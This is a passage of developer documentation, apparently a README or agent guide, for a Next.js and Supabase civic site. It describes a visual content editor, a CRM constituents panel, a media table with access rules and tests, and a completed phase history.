- **Direct in-place editing suite**: Click any text block or copy region to edit inline with floating formatting toolbar (Bold, Italic, Underline, Strikethrough, Inline Code, Highlight mark, Bullet/Numbered lists, Link/Unlink, Clear formatting, Heading 2/3 and Paragraph block format quick switchers, live word/character counters).
- **Direct S3 image replacement & 1-click device upload**: Click any `<img>` tag to summon the image asset pill, replacing assets via `CRMMediaLibraryModal`, directly uploading replacement files from desktop via `uploadCRMMedia`, or updating accessibility `alt` text with instant backend persistence.
- **Dynamic ResizeObserver tracking**: Uses a `ResizeObserver` on `[data-visual-edit-root]` debounced with `requestAnimationFrame` to keep section overlays and bounding boxes pixel-perfect during inline text expansion and dynamic DOM mutations.
- **Interactive controls protection**: Tabs, accordions, audio players, dialog triggers, and civic buttons (`[role="tab"]`, `[data-civic-control]`, `.audio-player`, etc.) are protected from `contentEditable` hijacking.
- **Responsive viewport simulator**: Interactive Desktop (100%), Tablet (768px), and Mobile (390px) framed preview modes directly in the editor sidebar.
- **CRM Visual Broadcast Composer enhancements**: Email canvas viewport simulation (100% full width, 600px email standard, 375px mobile phone) and real-time word count & reading time estimation stats in `VisualComposerCanvas.tsx`.
- **Per-section CRUD**: Every section has a floating action pill (frame on/off, edit, duplicate, move up/down, add below, delete with `ConfirmAction`)
- **Block editor modal**: Rich editing for all 11 block types (heading, paragraph, bulletList, orderedList, quote, callout, code, image, divider, table, button) with inline toolbar (bold, italic, code, strikethrough, link)
- **Unified editor sidebar** (`VisualEditorSidebar.tsx`): One fixed right panel with three context zones — default (toolbar), inline-edit (amber), image-edit (sky). It owns undo/redo (Cmd+Z/Shift+Z), save, badges/frames toggles, viewport simulator (desktop/tablet/mobile), theme toggle, section navigator, add block menu (Radix `DropdownMenu`, never hover-only), media library, revisions, settings, CRM Studio link; its collapsed state is a `w-12` icon strip persisted under `visual_edit_dock_collapsed`. Replaces the former bottom dock and the two floating rails; the old browser surfaces remain recoverable at `git show HEAD:src/components/visual-edit/VisualEditOverlay.tsx`.
- **Media library**: `CRMMediaLibraryModal` (reused from CRM composer) for Supabase Storage `media` bucket pick/upload
- **Revisions**: `getContentRevisions` / `restoreContentRevision` with `ConfirmAction`
- **Settings modal**: Edit title, slug, status (publish/draft), featured image
- **Backend health**: Probes DB, Storage, Edge Functions (`getCRMEdgeFunctionHealth`)
- **CRM Panel**: `CRMPanel` (see below)

**Invariants:**
- Header button is icon-only master switch; per-section controls live on section pills + drawer `EditorialDrawerRow`
- All modals follow the reader's palette (`bg-surface-card`, `text-foreground`, etc.); sidebar/pills/frames stay dark chrome (`bg-secondary`)
- Add Block menu is a Radix `DropdownMenu` (click-to-open, keyboard accessible), never hover-only
- Hidden frames recover via per-block frame switch in sidebar block bar

### CRM Panel in Visual Editor (`src/components/visual-edit/CRMPanel.tsx`)

A `Dialog` opened from the overlay sidebar (`Constituents` button, `UsersRound` icon). Reuses existing CRM actions and components.

**Capabilities:**
- **Search constituents**: `getCRMContacts({ query, consent, page, pageSize })`
- **Create/edit contact**: Reuses `CRMContactEditorModal` (optimistic concurrency via `expectedUpdatedAt`)
- **Delete contact**: `deleteCRMContact` behind `ConfirmAction`
- **Consent tri-state**: `setCRMEmailConsent` with `opted_in` / `opted_out` / `unasked`
- **Follow-ups**: Reuses `CRMTaskForm` via `addCRMTask` / `getCRMTasksForContact`
- **Notes** — `crm_activities` timeline (`getCRMContactDetail`), with add (`addCRMNote`), in-place edit (`updateCRMNote`) and `ConfirmAction` delete (`deleteCRMNote`). Existing `notes` column kept.
- **Task mutation** — `setCRMTaskStatus` toggle + edit (`updateCRMTask`) + `ConfirmAction` delete (`deleteCRMTask`)
- **Consent** — derived from `crm-filters.ts` (`ConsentFilter`, `consentLabel`, `splitActiveValues`); local `consentFromDoNotEmail` removed
- **Segments** — read-only chips + `/admin/crm/segments` link (using overlay `<a>` precedent); stray `{}` JSX artifact removed; `generateMetadata` fixed to use `pageMetadata`
- Tests: `src/components/visual-edit/__tests__/CRMPanel.test.tsx` scaffolded per `VisualEditOverlay.test.tsx` convention (`createRoot`, hoisted mocks, `ConfirmAction` stub)

**All mutations through existing server actions** (`src/lib/actions/crm.ts`). No email sending from overlay — send paths are E2E-refused and dispatch live Edge Functions.

### `content_media` Table (`supabase/migrations/20261011000000_content_media_hardening.sql`)

Tracks per-page media items for the visual editor.

- Columns: `id`, `content_id`, `name`, `path`, `url`, `mime_type`, `size`, `width`, `height`, `alt_text`, `caption`, `folder`, `sort_order`, `created_at`, `updated_at`
- RLS: Public read only for published parent content; Admin full manage
- Actions: `getContentMedia`, `createContentMediaRow`, `updateContentMediaRow`, `deleteContentMediaRow`, `uploadAndCreateContentMedia` (in `src/lib/actions/content-media.ts`)
- Types: `src/types/content-media.ts` (manual until migration lands + `bun run types:generate`)
- Tests: `src/lib/__tests__/content-media.test.ts` (19 tests, all on the shared
  row-based mock). It used to hand-roll a builder whose `maybeSingle()` answered
  a no-match read with an *error* — the inverse of PostgREST's
  `{ data: null, error: null }` — so `assertContentPublished`'s error-only guard
  passed every green test while drafts sailed through in production. The guard
  now also refuses `data === null`, and the suite is converted to
  `createMockAdminClient`.

---

## Migration Roadmap

All phases are complete. This section is kept for historical context.

<details>
<summary>Phase history</summary>

**Phase 1 — Core Infrastructure** ✅
Supabase schema, Next.js 16 project scaffold, Header/Footer.

**Phase 2 — Feature Parity** ✅
Home page hero, product catalog + detail pages, cart + Stripe checkout, Logbook (blog) with spam filtering.

**Phase 3 — Content & Assets** ✅
Static pages (FAQs, About, Partners, Gallery), partner logos, community gallery, Sledger Rigs, legal pages.

**Phase 4 — Production Hardening** ✅
README/AGENTS/CLAUDE docs, ProductCard + Gallery design hardening, end-to-end QA, Stripe live keys.

**Phase 5 — Stack Hardening** ✅
- Error telemetry: `error_reports` table (anon insert-only RLS) + rate-limited `/api/report-error` wired into `error.tsx` / `global-error.tsx`. Both boundaries now also file to Sentry (`indivisiblefairoaks-web` project) via `Sentry.captureException` — dual reporting, neither channel replaces the other; the SDK stays disabled wherever no DSN is set.
- Full-text search: weighted `tsvector` generated columns + GIN indexes + ranked RPC (`search_content`); `/search` uses FTS with ILIKE fallback.
- A11y regression gate: `@axe-core/playwright` over 12 public routes; serious/critical violations fail CI. `/admin` is excluded from that public-route scan; the seeded admin suite adds axe coverage for `/admin/crm` and the visual-edit overlay.
- Contrast remediation: `--primary-ink` token for lime-on-light text; lime-bg CTAs use dark text; raw lime reserved for dark non-text accents.
- Bundle hygiene: removed dead `mime-types`; React Query devtools dev-only gated.
- Cart crash fix: `env.ts` was spreading `process.env` (empty client stub → ZodError). Public vars now use dotted property access (inlined by bundler); spreads are server-only.
- Contact email delivery: `notify-contact` Edge Function invoked directly from the server action; atomic `email_sent_at` claim prevents duplicate sends; global 20/10-min volume cap resists anon floods; opt-in sender copy locked to the submitter's own address.
- Daily compatibility workflow: nightly CI with frozen install, lint/types/unit/build/e2e, live health probes, advisory AI diff review (never gates CI).
- RLS role-repair: `scripts/rls-role-repair.mjs` — the recreate-and-rebind playbook for orphaned policy→role OID references. It is a script rather than a migration because it responds to a re-provisioning event, not to a schema change.

</details>

<!-- BEGIN:nextjs-agent-rules -->

## This is NOT the Next.js you know

This version has breaking changes — APIs, conventions, and file structure may all differ from your training data. Read the relevant guide in `node_modules/next/dist/docs/` (resolved from this file's directory; in monorepos the `next` package may not be visible from the repo root) before writing any code. Heed deprecation notices.

This block is written and re-added by `next dev` — verify at `node_modules/next/dist/server/lib/generate-agent-files.js`. Removing it from a diff only re-creates the uncommitted change; committing it with your work keeps the tree clean.

<!-- END:nextjs-agent-rules -->
